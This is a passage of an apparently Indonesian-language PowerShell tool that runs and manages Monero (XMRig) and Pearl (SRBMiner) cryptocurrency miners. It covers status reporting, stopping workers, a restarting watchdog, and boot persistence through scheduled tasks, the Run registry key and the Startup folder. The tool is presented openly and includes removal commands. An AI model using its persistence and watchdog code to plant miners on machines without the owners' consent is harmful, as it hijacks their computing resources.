        "MANIFEST_BOOT_SCRIPT=`"$($State.BootScript)`""
        "MANIFEST_WD_SCRIPT=`"$($State.WatchdogScript)`""
        "MANIFEST_LOG=`"$($Cfg.LogFile)`""
        "MANIFEST_ERR_LOG=`"$($Cfg.ErrLog)`""
        "MANIFEST_PID_FILE=`"$($Cfg.PidFile)`""
        "MANIFEST_WD_PID_FILE=`"$($State.WatchdogPidFile)`""
        "MANIFEST_AUTOSTART=`"$($Cfg.Autostart)`""
        "MANIFEST_AUTOSTART_METHOD=`"$($State.AutostartMethod)`""
        "MANIFEST_AUTOSTART_REF=`"$($State.AutostartRef)`""
        "MANIFEST_HUGEPAGES_PRIV=`"$($State.HugepagesPriv)`""
    )
    [System.IO.File]::WriteAllLines($State.ManifestFile, $lines, [System.Text.Encoding]::UTF8)
}

function Show-ReadyBanner {
    $wdLabel = if ($State.ServiceManaged -eq '1') {
        "$($State.AutostartMethod) (supervisor loop + RestartOnFailure)"
    } elseif ($Cfg.Watchdog -eq '1' -and $State.WatchdogPid -gt 0) {
        "ACTIVE (PID $($State.WatchdogPid))"
    } else { 'off' }

    if ($State.ActiveEngine -eq 'cpu') {
        $title = 'Monero (XMR) CPU Miner Running'
        $binShow = $State.XmrigBin
        $modeShow = "cpu/rx0 | threads=$($State.XmrThreadsLabel) | tls=$($State.XmrTlsResolved)"
    } else {
        $title = 'Pearl (PRL) GPU Miner Running'
        $binShow = $State.MinerBin
        $modeShow = $Cfg.Mode
    }

    $rule = '--------------------------------------------------------------------------'
    $e = [Console]::Error
    $e.WriteLine('')
    $e.WriteLine($rule)
    $e.WriteLine("  $title (v$ScriptVersion)")
    $e.WriteLine($rule)
    $e.WriteLine("  Topology     : [$($State.TopologyId)] $($State.TopologyDesc)")
    $e.WriteLine("  Miner PID    : RUNNING (PID $($State.MinerPid)) | Worker: $($State.WorkerSafe)")
    $e.WriteLine("  Watchdog     : $wdLabel")
    $e.WriteLine("  Autostart    : $($State.AutostartStatus)")
    if ($State.AutostartRef -ne '-') { $e.WriteLine("  Boot Ref     : $($State.AutostartRef)") }
    if ($State.ActiveEngine -eq 'cpu') { $e.WriteLine("  Hugepages    : SeLockMemoryPrivilege=$($State.HugepagesPriv)") }
    $e.WriteLine("  Pool         : $($State.SelectedPool) ($($State.PoolStatus))")
    $e.WriteLine("  Mode/Wallet  : $modeShow | $($State.FullWallet)")
    $e.WriteLine("  Binary       : $binShow")
    $e.WriteLine("  Runner       : $($State.RunnerScript)")
    $e.WriteLine("  Self-test    : $($State.SelftestStatus)")
    $e.WriteLine("  Log Miner    : $($Cfg.LogFile)")
    $e.WriteLine("  Log Watchdog : $($Cfg.ErrLog)")
    $e.WriteLine($rule)
}

function Find-ManagedWorkers {
    $wks = New-Object System.Collections.Generic.List[string]
    foreach ($dir in (Get-KnownStateDirs)) {
        Get-ChildItem -Path $dir -File -ErrorAction SilentlyContinue | ForEach-Object {
            if ($_.Name -match '^miner_manifest_(.+)\.env$') {
                $w = $matches[1]; if (-not $wks.Contains($w)) { [void]$wks.Add($w) }
            } elseif ($_.Name -match '^srbminer_wd_(.+)\.pid$') {
                $w = $matches[1]; if (-not $wks.Contains($w)) { [void]$wks.Add($w) }
            } elseif ($_.Name -match '^srbminer_(.+)\.pid$') {
                $w = $matches[1]; if (-not $wks.Contains($w)) { [void]$wks.Add($w) }
            }
        }
    }
    try {
        $svc = New-Object -ComObject 'Schedule.Service'
        $svc.Connect()
        foreach ($t in $svc.GetFolder('\').GetTasks(0)) {
            if ($t.Name -match '^SetupMiner-(.+)$') {
                $w = $matches[1]; if (-not $wks.Contains($w)) { [void]$wks.Add($w) }
            }
        }
    } catch {}
    $runKey = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
    try {
        $props = Get-ItemProperty -Path $runKey -ErrorAction SilentlyContinue
        if ($props) {
            foreach ($p in $props.PSObject.Properties) {
                if ($p.Name -match '^SetupMiner-(.+)$') {
                    $w = $matches[1]; if (-not $wks.Contains($w)) { [void]$wks.Add($w) }
                }
            }
        }
    } catch {}
    if ($env:APPDATA) {
        $sd = Join-Path $env:APPDATA 'Microsoft\Windows\Start Menu\Programs\Startup'
        Get-ChildItem -Path $sd -Filter 'SetupMiner-*.cmd' -ErrorAction SilentlyContinue | ForEach-Object {
            if ($_.Name -match '^SetupMiner-(.+)\.cmd$') {
                $w = $matches[1]; if (-not $wks.Contains($w)) { [void]$wks.Add($w) }
            }
        }
    }
    return @($wks)
}

function Get-ManifestEngine {
    param([string]$Worker)
    foreach ($dir in (Get-KnownStateDirs)) {
        $mf = Join-Path $dir "miner_manifest_${Worker}.env"
        if (Test-Path -LiteralPath $mf) {
            $ln = Get-Content -LiteralPath $mf -ErrorAction SilentlyContinue | Where-Object { $_ -match '^MANIFEST_ENGINE=' } | Select-Object -First 1
            if ($ln) { return ($ln -replace '^MANIFEST_ENGINE=', '').Trim('"') }
        }
    }
    return 'unknown'
}

function Remove-WorkerManifests {
    param([string]$Worker)
    foreach ($dir in (Get-KnownStateDirs)) {
        Remove-Item -LiteralPath (Join-Path $dir "miner_manifest_${Worker}.env") -Force -ErrorAction SilentlyContinue
    }
}

function Invoke-Status {
    $workers = Find-ManagedWorkers
    if ($workers.Count -eq 0) {
        Log-Warn 'STOPPED (tidak ada worker miner/watchdog/autostart terdaftar)'
        exit 1
    }
    $anyRun = $false
    foreach ($wk in $workers) {
        $eng = Get-ManifestEngine $wk
        $asStat = Get-AutostartStatus $wk
        $mAlive = 0; $wAlive = 0
        foreach ($dir in (Get-KnownStateDirs)) {
            if ($mAlive -eq 0) { $mAlive = Read-AlivePid (Join-Path $dir "srbminer_${wk}.pid") 'miner' $wk }
            if ($wAlive -eq 0) { $wAlive = Read-AlivePid (Join-Path $dir "srbminer_wd_${wk}.pid") 'watchdog' $wk }
        }
        if ($mAlive -eq 0) {
            $ms = Get-MatchingMinerPids $wk
            if ($ms.Count -gt 0) { $mAlive = $ms[0] }
        }
        if ($mAlive -gt 0) {
            $owner = '?'
            $pi = Get-ProcInfo $mAlive
            if ($pi) {
                try {
                    if ($pi -is [Microsoft.Management.Infrastructure.CimInstance]) {
                        $o = Invoke-CimMethod -InputObject $pi -MethodName GetOwner -ErrorAction Stop
                    } else {
                        $o = $pi.GetOwner()
                    }
                    if ($o -and $o.User) { $owner = $o.User }
                } catch {}
            }
            Log-Ok "MINER RUNNING worker=$wk engine=$eng (PID $mAlive, User=$owner) | autostart=$asStat"
            $anyRun = $true
        } else {
            Log-Warn "MINER STOPPED worker=$wk engine=$eng | autostart=$asStat"
        }
        if ($wAlive -gt 0) {
            Log-Ok "WATCHDOG/SUPERVISOR ACTIVE worker=$wk (PID $wAlive)"
            $anyRun = $true
        }
    }
    if ($anyRun) { exit 0 } else { exit 1 }
}

function Invoke-DisableAutostart {
    if ($Cfg.StopAll -eq '1') {
        $workers = Find-ManagedWorkers
        if ($workers.Count -eq 0) { Log-Warn 'Tidak ada worker yang ditemukan.'; return }
        foreach ($w in $workers) {
            Remove-AutostartForWorker $w
            Log-Ok "Autostart boot dihapus untuk worker '$w'."
        }
        return
    }
    $target = $State.WorkerSafe
    if ($State.ExplicitWorker -eq '0') {
        $workers = Find-ManagedWorkers
        if ($workers.Count -eq 1) {
            $target = $workers[0]
            Log-Info "Auto-target worker: $target"
        } elseif ($workers.Count -gt 1) {
            Fail-Exit "Ditemukan >1 worker ($($workers -join ', ')). Tentukan --worker NAME atau --all."
        }
    }
    Remove-AutostartForWorker $target
    Log-Ok "Autostart boot dihapus untuk worker '$target'."
}

function Invoke-Stop {
    if ($Cfg.StopAll -eq '1') {
        $workers = Find-ManagedWorkers
        if ($workers.Count -eq 0) { Log-Warn 'Tidak ada instance yang ditemukan.'; return }
        $fail = $false
        foreach ($w in $workers) {
            if (-not (Stop-Worker $w)) { $fail = $true }
            if ($Cfg.DisableAutostart -eq '1') {
                Remove-AutostartForWorker $w
                Remove-WorkerManifests $w
            }
        }
        if ($fail) { Fail-Exit 'Sebagian proses gagal dihentikan (cek hak Administrator).' }
        if ($Cfg.DisableAutostart -eq '1') {
            Log-Ok 'Semua worker dihentikan & autostart boot dihapus.'
        } else {
            Log-Ok 'Semua instance miner yang dikelola telah dihentikan.'
            Log-Info 'Catatan: jika autostart boot aktif, worker akan mulai lagi saat reboot (--stop --all --disable-autostart).'
        }
        return
    }

    $target = $State.WorkerSafe
    if ($State.ExplicitWorker -eq '0') {
        $active = New-Object System.Collections.Generic.List[string]
        foreach ($wk in (Find-ManagedWorkers)) {
            $alive = $false
            foreach ($dir in (Get-KnownStateDirs)) {
                if ((Read-AlivePid (Join-Path $dir "srbminer_${wk}.pid") 'miner' $wk) -gt 0 -or
                    (Read-AlivePid (Join-Path $dir "srbminer_wd_${wk}.pid") 'watchdog' $wk) -gt 0) {
                    $alive = $true; break
                }
            }
            if (-not $alive -and (Get-MatchingMinerPids $wk).Count -gt 0) { $alive = $true }
            if ($alive) { [void]$active.Add($wk) }
        }
        if ($active.Count -eq 1) {
            $target = $active[0]
            Log-Info "Auto-target worker aktif: $target"
        } elseif ($active.Count -gt 1) {
            Fail-Exit "Ditemukan >1 worker aktif: $($active -join ', '). Tentukan --worker NAME atau --stop --all."
        }
    }

    if (-not (Stop-Worker $target)) { Fail-Exit "Gagal menghentikan worker '$target'." }
    if ($Cfg.DisableAutostart -eq '1') {
        Remove-AutostartForWorker $target
        Remove-WorkerManifests $target
        Log-Ok "Worker '$target' dihentikan & autostart boot dihapus."
    } else {
        Log-Ok "Worker '$target' berhasil dihentikan."
        $asNow = Get-AutostartStatus $target
        if ($asNow.StartsWith('ENABLED')) {
            Log-Info "Autostart boot masih aktif ($asNow); gunakan --disable-autostart untuk menghapus."
        }
    }
}

function Invoke-Run {
    Auto-DecideExecutionPlan
    Show-Plan
    if ($State.Compatible -ne '1') {
        Fail-Exit 'Mesin tidak kompatibel - lihat bagian Blocker di atas.'
    }
    Validate-WalletAndMode
    Provision-MinerBinary
    Optimize-CpuHugepages
    Probe-MinerDevices
    if (-not (Stop-Worker $State.WorkerSafe)) {
        Fail-Exit "Gagal membersihkan proses lama worker '$($State.WorkerSafe)'."
    }
    Write-RunnerScripts
    if ($Cfg.Watchdog -eq '1') { Write-WatchdogScript }
    if ($Cfg.Autostart -eq '1') {
        Write-BootScript
        if (-not (Install-AutostartForWorker)) {
            Log-Warn 'Autostart boot gagal dipasang; melanjutkan tanpa persistensi reboot.'
        }
    }
    Start-MinerProcess
    Test-VerifyRuntime
    Start-WatchdogDaemon
    Write-Manifest
    Show-ReadyBanner
}

# [7] Entrypoint
try {
    Parse-Args $args
    Init-RuntimePaths
    switch ($Cfg.Action) {
        'help'              { Show-Help }
        'version'           { Write-Host "$ScriptName v$ScriptVersion" }
        'status'            { Invoke-Status }
        'stop'              { Invoke-Stop }
        'disable_autostart' { Invoke-DisableAutostart }
        'plan'              { Auto-DecideExecutionPlan; Show-Plan }
        'check' {
            Auto-DecideExecutionPlan
            Show-Plan
            if ($State.Compatible -eq '1') { exit 0 } else { exit 2 }
        }
        'run'               { Invoke-Run }
        default             { Fail-Exit "Action internal tidak valid: $($Cfg.Action)" }
    }
} finally {
    Invoke-Cleanup
}
